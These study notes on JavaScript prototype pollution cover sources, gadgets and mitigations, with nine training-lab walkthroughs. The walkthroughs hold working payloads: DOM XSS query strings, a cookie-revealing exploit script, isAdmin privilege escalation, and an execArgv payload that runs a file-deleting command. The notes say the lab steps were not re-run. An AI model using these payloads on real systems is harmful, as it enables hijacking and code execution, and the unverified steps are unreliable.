[Home](../README.md) / [Web security](README.md) / Browser attacks

# Prototype pollution

| Reference | Details |
|---|---|
| **Summary** | Attacker-controlled properties added to a JavaScript prototype affect other objects. |
| **Impact** | DOM XSS in the browser. Privilege escalation or code execution on the server. |
| **Typical severity** | Medium to Critical |
| **CWE** | [CWE-1321](https://cwe.mitre.org/data/definitions/1321.html) |
| **OWASP Top 10 (2025)** | A05 Injection |
| **Where to test** | URL query and fragment parsing, JSON merge functions, Node.js APIs |
| **Tools** | DOM Invader, Burp Suite |
| **Remediation** | Block `__proto__`, `constructor` and `prototype` keys, or allow only known keys. |
| **Practice** | 9 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Key terms](#key-terms) · [Pollution sources](#pollution-sources) · [Pollution sinks](#pollution-sinks) · [Pollution gadgets](#pollution-gadgets) · [Labs: in the browser](#labs-in-the-browser) · [Labs: on the server](#labs-on-the-server) · [Mitigation](#mitigation)

## Description

JavaScript objects inherit properties from a shared prototype. If an attacker can add a property to it, other objects receive that property too.

## Impact

- **In the browser:** usually DOM XSS and its consequences.
- **On the server:** admin rights, changed behaviour, denial of service or code execution.
- One change affects every object, so testing can disrupt the application for all users. Test with care.

## Key terms

| Term | Meaning | Example |
|---|---|---|
| Object | A set of key and value pairs | `{username: "wiener"}` |
| Method | A function that belongs to an object | `user.login()` |
| Source | Where input from an outside party enters | `document.cookie` |
| Sink | A function that can run or display it | `eval()`, or `alert()` in tests |
| Gadget | Existing code that passes the property to a sink | `alert(obj.message)` |

## Pollution sources

### a. Through the URL

```text
https://vulnerable-website.com/?__proto__[evilProperty]=payload
```

Unsafe merging code then does this, which affects all objects:

```javascript
targetObject.__proto__.evilProperty = 'payload';
```

### b. Through JSON

`JSON.parse()` treats `__proto__` as an ordinary key, so it stays in the object:

```javascript
const objectLiteral = {__proto__: {evilProperty: 'payload'}};
const objectFromJson = JSON.parse('{"__proto__": {"evilProperty": "payload"}}');

objectLiteral.hasOwnProperty('__proto__');   // false
objectFromJson.hasOwnProperty('__proto__');  // true
```

When the app later merges that object, the prototype can be changed. An example that aims for admin rights:

```json
{"__proto__": {"admin": true}}
```

## Pollution sinks

A sink is a JavaScript function or page element that runs scripts or system commands and can be reached through the polluted property.

## Pollution gadgets

A gadget is existing code that reads an undefined property. If you set it on the prototype, that code uses your value. The labs below show several.

## Labs: in the browser

Select a lab to open its steps.

**DOM Invader**, in Burp's browser, can find sources and gadgets for you. Turn on its prototype pollution option.

<details>
<summary><b>Lab 1: DOM XSS via prototype pollution</b></summary>

**Goal:** Show an alert.

**Method:** A script is loaded from `config.transport_url`, which is undefined and can be set on the prototype.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Open `/?__proto__[foo]=bar`. In the console, `Object.prototype` now contains `foo`.
2. Read `searchLogger.js` and find `transport_url`.
3. Open:

```text
/?__proto__[transport_url]=data:,alert(1);
```

</details>

<details>
<summary><b>Lab 2: Alternative pollution vector</b></summary>

**Goal:** Show an alert.

**Method:** Bracket notation is not processed, but dot notation is. The `sequence` property reaches `eval()`.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Open `/?__proto__.foo=bar` and check `Object.prototype`.
2. Find `manager.sequence` in the script. The code adds `1` to it, which would break your payload.
3. End with a minus sign to keep it valid:

```text
/?__proto__.sequence=alert(1)-
```

</details>

<details>
<summary><b>Lab 3: Flawed sanitization</b></summary>

**Goal:** Show an alert.

**Method:** The filter removes `__proto__` only once, so a nested value remains after filtering.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. See that the normal payload is removed.
2. Open:

```text
/?__pro__proto__to__[transport_url]=data:,alert(1);
```

</details>

<details>
<summary><b>Lab 4: Pollution via browser APIs</b></summary>

**Goal:** Show an alert.

**Method:** `transport_url` is protected with `Object.defineProperty()`, but no `value` is defined, so it is inherited from the prototype.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Find `Object.defineProperty` in `searchLoggerConfigurable.js`. No `value` is given.
2. Open:

```text
/?__proto__[value]=data:,alert(1);
```

</details>

<details>
<summary><b>Lab 5: Pollution in third-party libraries</b></summary>

**Goal:** Show the victim's cookie.

**Method:** The gadget, `hitCallback`, is in a third-party library and can be identified with DOM Invader.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Turn on prototype pollution in DOM Invader and reload the page. It finds a source in the URL hash.
2. Click **Scan for gadgets**, then **Exploit** to confirm.
3. Put this on the exploit server and deliver it:

```html
<script>
location="https://YOUR-LAB-ID.web-security-academy.net/#__proto__[hitCallback]=alert%28document.cookie%29"
</script>
```

</details>

## Labs: on the server

These labs use the address form on **My account**, which sends JSON. If you break the server, use the lab's **Restart node application** button.

<details>
<summary><b>Lab 6: Privilege escalation</b></summary>

**Goal:** Become an admin and delete `carlos`.

**Method:** The response contains `isAdmin: false`. Setting the property on the prototype applies it to the user object.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Update your address and send the request to Repeater.
2. Add this to the JSON:

```json
"__proto__": {
  "isAdmin": true
}
```

3. The reply now says `isAdmin: true`.
4. Refresh the page, open the admin panel and delete `carlos`.

</details>

<details>
<summary><b>Lab 7: Detecting pollution when nothing is reflected</b></summary>

**Goal:** Prove the pollution without damaging the site.

**Method:** A harmless property, such as the error status code, confirms the pollution without affecting users.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Send broken JSON, for example with a missing comma. Note the error's `status`.
2. Repair it and add:

```json
"__proto__": {
  "status": 555
}
```

3. Break the JSON again. The error now says `555`.

</details>

<details>
<summary><b>Lab 8: Bypassing flawed input filters</b></summary>

**Goal:** Become an admin and delete `carlos`.

**Method:** `__proto__` is filtered, but `constructor.prototype` reaches the same object.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Confirm that the `__proto__` version changes nothing.
2. Add this instead:

```json
"constructor": {
  "prototype": {
    "isAdmin": true
  }
}
```

3. Refresh the page, open the admin panel and delete `carlos`.

</details>

<details>
<summary><b>Lab 9: Remote code execution</b></summary>

**Goal:** Delete `/home/carlos/morale.txt`.

**Method:** Maintenance jobs start new Node.js processes. A polluted `execArgv` property adds arguments that execute code.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. In the address request, add:

```json
"__proto__": {
  "execArgv": [
    "--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"
  ]
}
```

2. Open the admin panel and click **Run maintenance jobs**.

</details>

## Mitigation

- Block the keys `__proto__`, `constructor` and `prototype` when merging objects. A list of allowed keys is even better.
- Create objects without a prototype: `Object.create(null)`.
- Use `Map` and `Set` for data that comes from users.
- Freeze the prototype with `Object.freeze(Object.prototype)` after testing.
- Keep libraries updated.

---

Previous: [Cross-origin resource sharing (CORS)](25-cors.md) | Next: [WebSocket vulnerabilities](27-websockets.md)
